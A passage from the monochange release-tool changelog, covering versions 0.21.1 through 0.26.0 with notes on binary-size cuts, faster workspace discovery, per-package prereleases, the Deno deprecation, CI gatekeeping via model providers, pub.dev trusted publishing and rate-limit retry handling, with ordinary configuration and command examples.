- Replace `taplo` in `monochange_config::format_workspace_configuration` with native `toml_edit` formatting, eliminating `taplo`/`rowan` and speeding up `monochange format --check`.
- Replace `rmcp` and `schemars` in `monochange mcp` with a lightweight stdio JSON-RPC 2.0 server exposing the same 12 tools, schemas, and structured outputs. The `mcp` feature no longer pulls in `rmcp`.
- Replace `similar` in `monochange` diff rendering with a small internal Myers unified-diff implementation.
- Replace `oxc_parser` (`oxc_allocator`, `oxc_ast`, `oxc_parser`, `oxc_span`) in `monochange_ecmascript` with a zero-dependency JavaScript/TypeScript top-level export scanner.
- Eliminate duplicate `serde_json` `SliceRead` and `PrettyFormatter` monomorphizations across `monochange`, `monochange_classification`, `monochange_hosting`, `monochange_forgejo`, `monochange_github`, `monochange_npm`, and `monochange_deno`.
- Lock in the reduction with `scripts/cli-binary-size-baseline.json` and `scripts/binary-size.ts check` in CI:

```bash
cargo build --profile dist --locked -p monochange --bin monochange
node scripts/binary-size.ts check --bin target/dist/monochange
```

### 🐛 Fixed

#### Accelerate CLI discovery, linting, change creation, and release I/O

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #967](https://github.com/monochange/monochange/pull/967)

Workspace linting, change-file authoring, discovery, version syncing, and release preparation now avoid redundant filesystem walks, re-reads, and repeated manifest parsing across large monorepos.

On the `monochange` repository itself, `monochange run change --dry-run` drops from 135.7 ms to 13.4 ms (10.1x faster), `monochange check` drops from 167.9 ms to 45.6 ms (3.68x faster, reducing total syscalls from 29,798 to 3,370), and `build versioned file updates` during `prepare-release` drops from 38 ms to 23 ms (1.65x faster).

Key improvements and new library helpers:

- `monochange_core` adds `match_workspace_manifests_in_scan` to expand Cargo, npm, pnpm, Dart, Deno, and Python workspace member globs in memory against a pre-scanned manifest slice, and `WorkspaceDiscoveryScan::scan_pruned` to prune excluded subtrees before entering them.
- `monochange_lint` prunes configured `[lints].exclude` `/**` directory prefixes during the shared discovery scan, while `monochange_cargo`, `monochange_npm`, and `monochange_dart` lint suites reuse manifest contents and parsed ASTs collected during discovery instead of re-reading every manifest from disk.
- `monochange_config` skips `.git`, `.monochange`, `target`, `node_modules`, and other build directories during `auto_discover` walks.
- `monochange_analysis` adds `ChangeFrame::changed_files_for_paths` so semantic guardrail checks in `monochange` scope working-tree `git diff` and `git ls-files --others` queries to configured package paths instead of scanning unrelated fixture trees.
- `monochange_npm` adds `validate_pnpm_lock_text` and `update_pnpm_lock_text_validated` so `monochange` validates `pnpm-lock.yaml` once per release and mutates `Cargo.toml` documents in memory via a cached `toml_edit::DocumentMut` across multi-package updates.
- `monochange` skips full-workspace discovery in `plan_change_file` when every requested `--package` matches a configured package or group id, parallelizes release diff previews and prepared-release input hashing, scopes `git log` to pending changeset paths, batches release-tag retarget lookups and updates, and switches TOML/Deno version sync checks from O(workspace) to O(declared dependencies).

```rust
use std::path::Path;
use monochange_core::{Ecosystem, WorkspaceDiscoveryScan, match_workspace_manifests_in_scan};

let scan = WorkspaceDiscoveryScan::scan_pruned(
	Path::new("."),
	WorkspaceDiscoveryScan::ecosystem_bit(Ecosystem::Cargo),
	|rel| rel == Path::new("fixtures"),
);
let (manifests, unmatched) = match_workspace_manifests_in_scan(
	Path::new("."),
	&scan.cargo_manifests,
	&["Cargo.toml"],
	&["crates/*"],
	&[],
	None,
);
```

## [0.26.0](https://github.com/monochange/monochange/releases/tag/v0.26.0) (2026-12-10)

### 🚀 Feature

#### Plan, apply, and release per-package and per-group prereleases alongside stable packages

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #950](https://github.com/monochange/monochange/pull/950)

Enables mixed prerelease and stable releases across a workspace when individual packages or version groups opt into prerelease mode via `.monochange/overrides.toml` or inline `prerelease` overrides in `monochange.toml`.

###### Key behavior

- **Per-target prerelease planning and version detachment**:
  - Packages in a version group whose effective prerelease lane differs from their group automatically detach from lockstep group planning while in prerelease mode (getting their own prerelease target, tag, and prerelease state entry) and rejoin the group automatically once graduated back to stable.
  - Supports configurable `start_number` (e.g. `2.0.0-rc.1` vs `2.0.0-rc.0`), never-released packages (`0.0.0`, `0.1.0`, `0.1.0-alpha.0`, and tag-versioned packages), channel switches, severity escalation, and partial graduation.
- **Mixed dependency and changeset safety**:
  - Stable dependents are never bumped or rewritten to depend on a prerelease version (an explicit warning is emitted instead), while prerelease dependents still update when stable or prerelease dependencies release.
  - Changesets targeting both stable and prerelease owners are rewritten to retain only pending prerelease targets when the stable targets ship, instead of being deleted prematurely or duplicating notes.
- **Changelogs, hosted notes, floating tags, caching, and branch policy**:
  - Detached prerelease members are excluded from their group changelog's `member_ids` and still receive delta hosted release notes even when only their owning group declares a changelog file.
  - Floating tags move only for stable targets and are skipped for prerelease targets in the same release.
  - Prepared-release cache fingerprinting tracks `.monochange/overrides.toml`, and release branch policy validates per-target prerelease branch patterns.

### 📝 Changed

#### Deprecate Deno and JSR support

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #954](https://github.com/monochange/monochange/pull/954)

Deno packages (`deno.json`, `deno.jsonc`), the `deno` package type, and built-in publishing to `jsr` are deprecated and will be removed in monochange 1.0.0. Deno's maintainers will end official development of the Deno runtime one year after [Deno joined Cloudflare](https://deno.com/blog/cloudflare), so monochange is no longer investing in the ecosystem.

Nothing is removed yet. Deno packages are still discovered, versioned, and published, and `type = "deno"`, `[ecosystems.deno]`, and `registry = "jsr"` are still accepted, so no configuration needs to change now. Two things are different:

- monochange prints a warning whenever it discovers or loads a Deno package:

  Command:

  ```bash
  monochange discover
  ```

  **After (stderr):**

  ```text
  warning: Deno and JSR support is deprecated and will be removed in monochange 1.0.0; migrate Deno packages before upgrading
  ```

- Deno and JSR are no longer presented as supported ecosystems in the CLI and MCP server descriptions, the book, the README, or the bundled agent skill.

**Migration:** before upgrading to 1.0.0, move Deno packages out of monochange: remove their `[package.<id>]` entries, delete `[ecosystems.deno]`, and publish them with `deno publish` or `npx jsr publish` from your own CI. The [Ecosystems guide](https://monochange.github.io/monochange/guide/ecosystems.html) keeps the current status until then.

### 🐛 Fixed

- **Document per-package prerelease overrides and `.monochange/overrides.toml`.** Updates the starter `monochange.toml` template generated by `monochange init` with commented per-package and per-group `prerelease` override examples, and documents per-package/per-group prerelease mode, `start_number`, `.monochange/overrides.toml` (`overrides.schema.json`), group detachment and rejoining, never-released packages, mixed dependency isolation, and npm dist-tags across the configuration, setup, and assistant guides. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #951](https://github.com/monochange/monochange/pull/951)

#### Revamp CLI help, MCP descriptions, bundled agent skill, and MDT crate docs

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #958](https://github.com/monochange/monochange/pull/958)

Reorganizes and validates the CLI, MCP server, bundled agent skill, and Rust crate documentation against current workspace behavior from shared `mdt` templates:

- **Self-sufficient CLI help and MCP guidance**: Updates root and subcommand `--help` text (`cli.rs`, `cli_after_long_help.md`) and `monochange mcp` tool descriptions (`mcp.rs`) to document all supported ecosystems, the 12 MCP tools, the `skip_cli_snapshots = true` safety boundary, and offline skill commands (`monochange skill`, `monochange skill read <topic>`).
- **Complete 24-file bundled agent skill**: Expands `@monochange/skill` and `crates/monochange/skill/` with dedicated modules for ecosystems (`ecosystems`), MCP integration (`mcp`), rolling/cut release workflows (`release-workflows`), conditional CI gating (`ci-gatekeeper`), and product feedback components (`feedback`), alongside refreshed agent-grade examples (`mixed-workspace`, `mcp-and-ci`).
- **Unified MDT crate documentation**: Moves all publishable crates from `#![doc = include_str!("crate_docs.md")]` to direct `//!` module doc comments synchronized with crate `readme.md` files via `.templates/crates.t.md`, cleans superfluous inline comments, and fixes misplaced rustdoc comments in `monochange_go` and `xtask`.

## [0.25.0](https://github.com/monochange/monochange/releases/tag/v0.25.0) (2026-12-04)

### 🚀 Feature

#### Accelerate workspace discovery, validation, release planning, and analysis across the CLI and core crates

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #943](https://github.com/monochange/monochange/pull/943)

Introduces a single-pass, bitmask-pruned `WorkspaceDiscoveryScan` in `monochange_core` shared across all nine ecosystem adapters (`monochange_cargo`, `monochange_npm`, `monochange_deno`, `monochange_dart`, `monochange_python`, `monochange_go`, `monochange_gradle`, `monochange_swift`, `monochange_cocoapods`), along with cached `git_binary()` resolution and packed-ref `HEAD` reads (`read_head_commit_fast`).

Also switches the `monochange` CLI entrypoint to a synchronous dispatcher (`run_cli_binary_from_env_sync`) that answers `--version` and pure-sync subcommands without starting a Tokio runtime, adds parallel in-process Git blob SHA-1 fingerprinting in `prepared_release_cache`, adds `AnalysisSession::with_package_filter` and `analyze_release_trajectory_for_refs_in_session` alongside cached tree/snapshot lookups and snapshot-derived changed-file reads in `monochange_analysis`, optimizes release-record discovery with `--max-count=1` and concurrent reads, avoids whole-repo glob walks during config loading when globs are statically proven covered (`monochange_config`), parallelizes versioned-file and changeset updates in `workspace_ops`, and enables `panic = "abort"` in `[profile.dist]`.

### 🐛 Fixed

#### Keep `rustls` 0.23.48 builds warning-free under `-D warnings`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #946](https://github.com/monochange/monochange/pull/946)

- Scope `#[allow(deprecated)]` to the `rustls::crypto::ring::default_provider()` calls in `monochange_hosting::ensure_rustls_provider`, `monochange_publish::registry_client`, and `monochange_test_helpers::install_rustls_ring_provider` (and reuse `monochange_hosting::ensure_rustls_provider` in `monochange::ci::provider`), keeping `ring` for musl/Windows ARM64 cross-compilation and license policy compatibility while allowing `rustls 0.23.48+`.
- Update `Cargo.lock` to `rustls 0.23.48` so CI validates against the latest `rustls` patch release directly on `main`.

#### Accelerate GitHub release-cut lookups, tag creation, and branch ancestry checks

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #942](https://github.com/monochange/monochange/pull/942)

- **Single-query GitHub green-commit lookup**: Replace the sequential 41-request REST loop in `monochange_github::lookup_latest_green_commit` with a single GraphQL `statusCheckRollup` query and cache `gh auth token` per `PATH`.
- **Batched git tag and branch operations**: Batch tag resolution via `git for-each-ref`, batch tag creation and floating-tag moves via `git update-ref --stdin`, replace per-branch ancestry checks with `git for-each-ref --contains`, and avoid redundant release-record discovery during `tag-release`.
- **Parallelized release-cut & sync orchestration**: Parallelize independent git/GitHub checks in `prepare-release`, `sync-release`, and sticky banner updates, skip no-op banner `PATCH` requests, and filter `affected-packages --verify` semantic analysis to requested packages.

## [0.24.0](https://github.com/monochange/monochange/releases/tag/v0.24.0) (2026-12-03)

### 💥 Breaking Change

#### Add `opencode-go-decision` provider for `monochange ci decide`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #933](https://github.com/monochange/monochange/pull/933)

> **Breaking change:** `monochange::ci::CiDecisionProvider` and `monochange_config::CiModelProvider` are now `#[non_exhaustive]`, `CiDecisionProvider` gained the `OpencodeGoDecision` variant, and `CiModelProvider` gained `thresholds: Option<CiModelThresholds>`.
>
> Update exhaustive `match` arms on `CiDecisionProvider` to include `CiDecisionProvider::OpencodeGoDecision` and a wildcard (`_ => ...`) arm, and replace external struct literals constructing `CiModelProvider` with `CiModelProvider::new(...)` (setting optional fields afterward).

`monochange ci decide` now supports `provider = "opencode-go-decision"` under `[ci.model]` and `--provider opencode-go-decision` to query OpenCode Go's System One decision endpoint (`https://opencode.ai/inference/go/systemone/v1/systemone`, overridable via `OPENCODE_GO_DECISION_API_URL`, `[ci.model].url`, or `--api-url`) using `OPENCODE_GO_API_KEY` and defaulting to `gpt-6-luna-decision`. Each decide run sends one names-only `POST` with `User-Agent: monochange-ci/1.0` (and no `x-opencode-session` header), omitting `always = true` and learned-rule jobs, and evaluates valid per-job `noul` probabilities with `noul >= threshold[rigor]` (falling back per job to the workspace graph on invalid or missing `noul`).

```toml
[ci.model]
provider = "opencode-go-decision"
name = "gpt-6-luna-decision"

[ci.model.thresholds]
lenient = 0.70
balanced = 0.50
strict = 0.30
pedantic = 0.05
```

The built-in thresholds (`0.70` / `0.50` / `0.30` / `0.05`) are provisional and untuned; they will change after a held-out evaluation on a fresh scenario set, so pin `[ci.model.thresholds]` if you need stable behaviour.

```rust
// before
// let cfg = CiModelProvider { provider: "openrouter".into(), name: None, api_key_env: None, url: None };

// after
let mut cfg = monochange_config::CiModelProvider::new("opencode-go-decision");
cfg.thresholds = Some(monochange_config::DEFAULT_DECISION_THRESHOLDS);
```

#### Add rigor levels, default-skip jobs, and readable `[ci]` config

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #926](https://github.com/monochange/monochange/pull/926)

`monochange ci decide` and `monochange ci check` now support a readable `[ci]` schema with per-repo and per-job `default` (`"run"` or `"skip"`), `rigor` (`"lenient"`, `"balanced"`, `"strict"`, or `"pedantic"`), `[ci.model]` (requiring `https://` for `[ci.model].url`), `[ci.run_everything]`, and `[ci.ignore]`.

###### Breaking Rust API changes

- `monochange_config::CiSettings`: replaced flat legacy fields (`provider`, `model: Option<String>`, `ai_can_skip`, `max_skips_on_main`, `unconditional_events`, `unconditional_branches`, `unconditional_paths`, `ignore_paths`) with `default: CiDefault`, `rigor: CiRigor`, `model: CiModel`, `run_everything: CiRunEverything`, `ignore: CiIgnore`, and `deprecation_warnings: Vec<String>`. Update Rust consumers constructing or reading `CiSettings` to use the new structured fields.
- `monochange_config::CiJob`: added `default: Option<CiDefault>` and `rigor: Option<CiRigor>`. Update struct literals to specify both fields (or spread `..CiJob::default()`).
- `monochange::ci::CiDecisionRecord`: added `would_run: bool`. Update struct literals to populate `would_run` (existing JSON ledgers without `would_run` continue to deserialize with `would_run = run`).
- `monochange::ci::DEFAULT_OPENCODE_GO_API_URL`: updated value from `https://api.opencode.ai/v1/chat/completions` to `https://opencode.ai/inference/go/openai/v1/chat/completions`. Update tests or callers asserting the old constant value.
- `monochange::ci::DEFAULT_OPENCODE_GO_MODEL`: updated value from `deepseek-v4.1` to `deepseek-v4.1-flash` (used by both the `opencode-go` and `openai-compatible` presets). Update tests or callers asserting the old constant value.
- `monochange::ci::DEFAULT_OPENROUTER_MODEL`: updated value from `deepseek/deepseek-chat` to `deepseek/deepseek-v4.1-flash`. Update tests or callers asserting the old constant value.

The `opencode-go` provider now sends a fresh random UUID v4 `x-opencode-session` header on every `ci decide` request (including when the endpoint URL is overridden), the `openrouter` preset adds `"provider": {"sort": "throughput"}` and `"reasoning": {"effort": "low"}` to its request body (leaving every other preset's body unchanged), the provider whole-request timeout is raised from 15 s to 60 s (keeping the 5 s connect timeout) so slower model responses do not time out prematurely, and non-2xx provider errors now append a bounded (8 KiB read cap, 300-char truncated), API-key-redacted, single-line, GitHub-workflow-command-neutralized excerpt of the response body to the fallback reason. Whenever no model verdict is available (`model = "off"`, reserved `model = "account"`, provider timeout or error, unreadable reply, or a job omitted from the reply), `monochange ci decide` falls back to the workspace graph verdict at every rigor level and for both `default = "run"` and `default = "skip"` jobs so unknown changes still run instead of silently skipping. At `strict` and `pedantic` rigor, the model can no longer veto a run caused by an unowned changed file (even for `default = "skip"` jobs or when the job was also matched by a package dependency), and the job's decision reason states why the skip was overruled; `lenient` and `balanced` keep the model veto. Because `pedantic` disables `[ci.ignore].paths`, a root `README.md` typo or a changeset-only PR (`.changeset/*.md`) becomes an unowned change under `pedantic` and runs every model-governed job that has no package root or `paths` glob excluding it.

Pull request labels (`ci:rigor:<level>`) can raise rigor without lowering it, the `main` branch enforces a `strict` floor, `pedantic` bypasses `[ci.ignore].paths` so ignored files count as unowned changes, `[ci.run_everything].after_skips_on_main` forces only the job at the limit without setting `run-all=true`, and `model = "account"` parses cleanly as a reserved mode. Every decision record in JSON output and `.monochange/ci-memory.json` now includes `would_run` (rules 2–6 evaluated with the configured job or repo rigor — ignoring rule 1, per-job `after_skips_on_main`, PR rigor labels, and the `main` floor — still consulting a configured model under rule 1 without failing the gate), and `monochange ci verify` uses `would_run` (even overriding `--prior-decision y` on an exact commit match) so repositories with `[ci.run_everything] branches = ["main"]` still learn override rules from `main` failures. `run-all` in `--format github-outputs` is now `true` only for whole-run `[ci.run_everything]` triggers (with `decisions` unchanged), `--on-error run-all` prints an escaped `::error::` annotation and stderr fallback notice (exiting non-zero when `monochange.toml` cannot be loaded, and keeping default-skip jobs `false` with `run-all=false` and valid `--format json` stdout on later failures), and `monochange ci check` validates each job's `if:` expression against its effective default.

Legacy flat `[ci]` keys (`provider`, `ai_can_skip`, `max_skips_on_main`, `unconditional_*`, `ignore_paths`) remain supported with deprecation warnings in both `monochange ci` and `monochange check` (legacy AI `provider` without `rigor` or `ai_can_skip` defaults to `rigor = "strict"` to match the previous `ai_can_skip = false` default). Legacy configs keep the same job decisions on pull requests, with these exceptions:

- With `ai_can_skip = true`, runs on `main`/`master` now enforce a `strict` rigor floor.
- `max_skips_on_main` (`after_skips_on_main`) now applies per job rather than forcing every job or setting `run-all=true`.
- `run-all` in `--format github-outputs` is now `true` only for a whole-run `[ci.run_everything]` trigger.
- Under `--on-error run-all`, an unloadable config now prints an escaped `::error::` annotation and stderr notice and exits non-zero, while post-config failures emit `run-all=false` and keep `default = "skip"` jobs `false`.

Run `monochange migrate ci-config --dry-run` to preview the rewrite and `monochange migrate ci-config` to update `monochange.toml` in place while preserving comments.

**Before:**

```toml
[ci]
provider = "openrouter"
model = "deepseek/deepseek-v4.1-flash"
ai_can_skip = false
max_skips_on_main = 5
unconditional_events = ["schedule", "workflow_dispatch"]
ignore_paths = ["**/*.md", "docs/**"]

[ci.jobs.ios]
packages = ["leptoskit_ios"]
```

**After:**

```toml
[ci]
default = "run"
rigor = "strict"

[ci.model]
provider = "openrouter"
name = "deepseek/deepseek-v4.1-flash"

[ci.run_everything]
events = ["schedule", "workflow_dispatch"]
after_skips_on_main = 5

[ci.ignore]
paths = ["**/*.md", "docs/**"]

[ci.jobs.ios]
default = "skip"
rigor = "strict"
packages = ["leptoskit_ios"]
```

## [0.23.0](https://github.com/monochange/monochange/releases/tag/v0.23.0) (2026-11-28)

### 💥 Breaking Change

#### Require a release tag for trusted pub.dev packages

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #911](https://github.com/monochange/monochange/pull/911)

> **Breaking change:** `monochange step validate` and `monochange publish readiness` now fail for a pub.dev package that publishes with trusted publishing but whose releases create no tag, and `monochange publish packages` refuses to start a real run for it. See [the 0.23 migration guide](https://monochange.github.io/monochange/guide/migrations/0.23.html).

pub.dev only accepts a trusted upload from a run on the package's own release tag, so a package without one could never publish. The error names the section to change:

```text
error[config.invalid]: workspace validation failed

    `app_dart` publishes to pub.dev with trusted publishing, which only accepts an upload from a run on the package's release tag (`refs/tags/<tag>`), but monochange creates no tag for it. Set `tag = true` on `[package.app_dart]` so every release creates the tag, or set `publish.trusted_publishing = false` on `[package.app_dart]` to publish with a pub.dev token instead.
```

Set `tag = true` on the package, or on its group when the package belongs to one:

```toml
[package.app_dart]
path = "packages/app_dart"
type = "dart"
tag = true
```

Validation reads `monochange.toml` and the package manifests, never the environment, so a package that publishes with a `PUB_TOKEN` must also set `publish.trusted_publishing = false` to pass. Packages that set `publish.trusted_publishing = false`, use `publish.mode = "external"`, or are private (`publish_to: none` in `pubspec.yaml`) are unaffected.

### 🚀 Feature

#### Publish trusted pub.dev packages from their own release tag

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #911](https://github.com/monochange/monochange/pull/911)

A release that ships a trusted pub.dev package alongside packages for other registries now publishes cleanly. pub.dev only accepts an upload from a GitHub Actions run that a `push` or `workflow_dispatch` event started on the package's own tag (`refs/tags/<package tag>`). `monochange publish packages` checks the run's `GITHUB_REF`, `GITHUB_REF_TYPE`, and `GITHUB_EVENT_NAME` against that rule before uploading a pub.dev package that publishes with trusted publishing and no `PUB_TOKEN`:

- **When the run does not match**, the package is not uploaded and is marked `deferred_to_tag`. The run does not fail, and the packages after it still publish. Earlier versions attempted the upload, pub.dev rejected it, and every later package was skipped.
- **On the release's tags**, each package of the release publishes in exactly one run. A trusted pub.dev package publishes in the run on its own tag; every other package in the run on the primary tag, or without one, on its own tag or the first tag that no trusted pub.dev package uses. The runs on the release's other tags mark the package `skipped_out_of_scope`: it is not looked up on its registry and does not count against the run's rate limits, and its message names the run that publishes it. A run on a non-primary package tag, such as `web/v1.1.0`, therefore no longer publishes the release's other packages. `--package`, `--group`, and `--ecosystem` select from that plan and never move a package into another run.
- **On a branch or on a tag the release does not create**, every package but the trusted pub.dev packages publishes as before. A workspace without trusted pub.dev packages publishes exactly as before on every ref.

An empty `PUB_TOKEN` counts as no token, so the package still waits for its tag. The report lists each deferred package with its tag and the command that publishes it:

```text
Would publish (1)
  web  1.1.0  npm

Deferred to release tags (1)
  app_dart  0.2.1  pub_dev  app_dart/v0.2.1

The registry only accepts these packages from a `push` or `workflow_dispatch` run on their release tag. Publish each one from its tag:
  gh workflow run publish.yml --repo owner/repo --ref app_dart/v0.2.1
```

When the run is on the right tag but a `release` or `create` event started it, or the run has no `GITHUB_REF`, the package is still deferred and its message says what to change in the workflow. No run of that workflow can publish it, so the run ends with a warning that counts the packages left unpublished until the workflow's trigger or `GITHUB_REF` is fixed. With `--format json`, the package row carries the reason and the same details, and `summary.deferred` and `summary.out_of_scope` count the new statuses:

```json
{
	"package": "app_dart",
	"status": "deferred_to_tag",
	"deferred_to": {
		"reason": "wrong_ref",
		"tag": "app_dart/v0.2.1",
		"ref": "refs/tags/app_dart/v0.2.1",
		"command": "gh workflow run publish.yml --repo owner/repo --ref app_dart/v0.2.1"
	}
}
```

`reason` is `wrong_ref`, `wrong_ref_type`, `wrong_event`, or `unknown_ref`. The command dispatches the package's `publish.trusted_publishing.workflow` when it sets one, and is omitted when monochange cannot determine the workflow. `monochange publish readiness` checks every package in the release whichever ref it runs on. To publish every package, start one run of the publish workflow for each tag the release creates, from tag pushes or by dispatching it on each tag, and let the run on the primary tag (or, without one, on the first tag no trusted pub.dev package uses) dispatch each `deferred_to.command` it reports. Enable publishing from `push` and `workflow_dispatch` events on the package's pub.dev admin page.

#### Add sticky frozen release cuts and non-blocking post-release sync

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #924](https://github.com/monochange/monochange/pull/924)

High-velocity repositories where `main` advances faster than CI run times can now set `[source.pull_requests].strategy = "cut"` to cut a frozen release branch (`release/<cut_id>`) from a green commit on `main`, keep the Cut PR undisturbed while updating an idempotent status banner on subsequent pushes to `main`, and explicitly re-cut on demand with `--refresh` or `/refresh`.

Adds workspace-wide `[defaults].version_source` (`"manifest"` or `"tag"`), tag- and record-aware release planning (skipping changesets consumed by unsynced published tags and carrying forward rendered changelog entries chronologically), and the `SyncRelease` and `OpenSyncRequest` CLI steps supporting `semantic_pr`, `bookkeeping_only`, `merge_pr` (two-parent bridge commits without raw merge conflicts), and `none` sync modes.

```toml
[source.releases]
branches = ["release/*"]

[source.pull_requests]
strategy = "cut"
base = "main"

[source.pull_requests.cut]
branch_template = "release/{{ cut_id }}"
trigger = "sticky"
source_commit = "latest_green"

[source.pull_requests.sync]
mode = "semantic_pr"
```

### 🐛 Fixed

#### Reject skipped jobs as verification evidence

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #922](https://github.com/monochange/monochange/pull/922)

`monochange ci verify` no longer records `true_negative` for a job that never ran. A `skipped` or `cancelled` conclusion proves nothing about the gate decision, so the command now exits non-zero and writes no verification record; `success` remains the only conclusion that verifies a skip. This keeps the recorded skip rate and analytics honest instead of counting non-runs as successful gates.

**Before:**

```bash
monochange ci verify --job docs --conclusion skipped
# classification: true_negative
```

**After:**

```bash
monochange ci verify --job docs --conclusion skipped
# job `docs` concluded `skipped`; only `success` or `failure` verifies a gate decision, so no verification record was written
```

`monochange ci check --workflow` now requires every `needs.<gate>.outputs.decisions` reference in an `if:` expression to include a status-check override plus both fail-safe guards. GitHub implicitly wraps a bare job `if:` in `success() && (...)`, so `needs.<gate>.result != 'success'` alone never runs when the gate fails. The canonical gate is:

```yaml
if: >-
  !cancelled()
  && (needs.gate.result != 'success' || needs.gate.outputs.run-all == 'true' || fromJSON(needs.gate.outputs.decisions)['test-windows'])
```

`always()` is accepted in place of `!cancelled()`. Comments, `env:` values, and `run:` scripts are not expressions and are ignored.

#### Show rate-limit retries instead of waiting silently

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #923](https://github.com/monochange/monochange/pull/923)

A command that hit a rate limit used to sit without output while it waited to retry, so a release job looked hung for minutes. Every retry wait is now announced as a warning just before monochange waits, with what is retried, how long the wait is, and which retry it is:

```text
warning: GitHub rate limit hit, retrying GET /repos/acme/widgets/releases/tags/v1.2.0 in 1m (retry 1 of 3)
warning: monochange app rate limit hit, retrying hosted CommitRelease in 30s (retry 1 of 3)
```

In GitHub Actions each line is a `::warning` annotation, and with `--progress-format json` it is a `warning` event. `--quiet` hides them like any other warning.

**GitHub API (`monochange_github`).** Clients now use octocrab's `RetryConfig::HandleRateLimits`. A `429`, or a `403` that carries `retry-after` or `x-ratelimit-remaining: 0`, waits as long as GitHub asks (at least a minute for a `429` with no hint) and is retried up to three times. Before, a `429` was retried immediately three times, which GitHub's guidance warns can get an integration banned, and a primary rate limit failed at once. A `5xx` is still retried immediately and is now announced. Release tree writes keep their own capped backoff from the previous release, and changeset enrichment still skips rather than waits. GitHub clients also gain a 10 second connect timeout and a 60 second read timeout, so a stalled connection fails instead of hanging the command.

**Hosted operations (`monochange`).** When the monochange app answers `CommitRelease`, `OpenReleaseRequest`, or `monochange gh workflow run` with `429`, the CLI waits for the app's `Retry-After` (30 seconds without one) and sends the request again, up to three times, over RPC and over the REST fallback. A `Retry-After` longer than five minutes fails at once. Either way the error says what happened:

```text
hosted CommitRelease failed with HTTP 429 Too Many Requests: rate_limited. The monochange app kept rate limiting this request after 3 retries; rerun the job in a few minutes
```

The GitHub Actions OIDC token request now also retries a `429`, and its existing retries after a `5xx` or a dropped connection are announced.

**Forgejo (`monochange_forgejo`).** Release and pull request calls now use the shared provider client with its 10 second connect and 30 second request timeouts, like GitLab and Gitea. Before, they had no timeout and could wait forever on an unresponsive server.

**`monochange_hosting`.** The new `retry` module holds the shared pieces: `warn_retry(&RetryNotice { .. })` emits the warning, `retry_after(&headers)` reads a `Retry-After` in seconds, and `format_wait` renders a wait such as `2m 30s`.

## [0.22.1](https://github.com/monochange/monochange/releases/tag/v0.22.1) (2026-11-27)

### Changed

- **No package-specific changes were recorded; `monochange` was updated to 0.22.1 as part of group `main`.**

## [0.22.0](https://github.com/monochange/monochange/releases/tag/v0.22.0) (2026-11-25)

### 🚀 Feature

#### Dispatch GitHub Actions workflows through the monochange app

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #866](https://github.com/monochange/monochange/pull/866)

`monochange gh workflow run` dispatches a workflow in a connected repository without a personal access token. The command mirrors the useful part of `gh workflow run`:

```bash
monochange gh workflow run release.yml --repo monochange/actions --ref main
monochange gh workflow run release-pr-merge.yml --repo monochange/actions -f pull_request=103
```

A GitHub Actions job authenticates with its OIDC token by granting `id-token: write`; local runs use `--hosted-auth token` and a deployment `MONOCHANGE_TOKEN`. The monochange app checks that an OIDC caller and the target repository belong to the same GitHub App installation, so an organisation repository can dispatch a sibling repository's release workflow while other installations remain isolated. `--dry-run` validates the target without starting a run, and `--field KEY=VALUE` passes workflow inputs.

The new `HostedWorkflowDispatchRequest` and `HostedWorkflowDispatchResponse` types expose the same contract to other clients. `publish.yml` now uses the command to refresh the `monochange/actions` release PR after a CLI release, replacing the `MONOCHANGE_ACTIONS_TOKEN` credential.

### 📝 Changed

#### Call the monochange app's hosted release operations over RPC

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #903](https://github.com/monochange/monochange/pull/903)

Hosted `CommitRelease`, `OpenReleaseRequest`, and `monochange gh workflow run` now call the monochange app's leptoskit RPC operations: `POST /api/hosted_release_commit`, `/api/hosted_release_request`, and `/api/hosted_workflow_dispatch`, with the request sent as `{"request": ...}`. Failure messages keep their `hosted CommitRelease failed with HTTP 409 Conflict: ...` shape, and now show the app's `message` instead of the raw JSON body, so the `monochange/actions` hosted-release hints still match.

Deployments that predate the RPC operations, including self-hosted apps set through `MONOCHANGE_HOSTED_URL`, keep working: when the RPC route answers `404` without an RPC error body, the CLI sends the same request to the REST route (`/api/release-commits`, `/api/release-requests`, `/api/workflow-dispatches`). A `404` that carries an RPC error, such as a repository without the monochange GitHub App, is reported as is.

A request that cannot reach the app now reads `hosted OpenReleaseRequest request failed: ...` instead of `hosted OpenReleaseRequest failed: ...`, matching the other hosted operations.

### 🐛 Fixed

#### Prefer configured package IDs over shared published names

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #889](https://github.com/monochange/monochange/pull/889)

`monochange preview` and `resolve_package_reference` now honor an exact configured package ID before matching published names. Repositories can keep a Rust ID unprefixed while assigning the same-name Dart package a distinct ID:

```toml
[package.shared]
path = "crates/shared"

[package."dart:shared"]
path = "packages/shared"
type = "dart"
```

A changeset targeting `shared` selects Rust and one targeting `dart:shared` selects Dart. This previously failed as ambiguous despite the explicit IDs. Unconfigured published names still resolve when unique and still report ambiguity when they identify multiple packages. Canonical IDs and manifest/directory paths continue to resolve in both direct and cached lookup paths.

## [0.21.1](https://github.com/monochange/monochange/releases/tag/v0.21.1) (2026-11-08)

### 🚀 Feature

#### Add a config-driven `monochange ci` gatekeeper with the full workspace graph

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #867](https://github.com/monochange/monochange/pull/867)

`monochange ci` gates CI jobs from declarative `[ci]` configuration in `monochange.toml` instead of hand-listing packages per job:

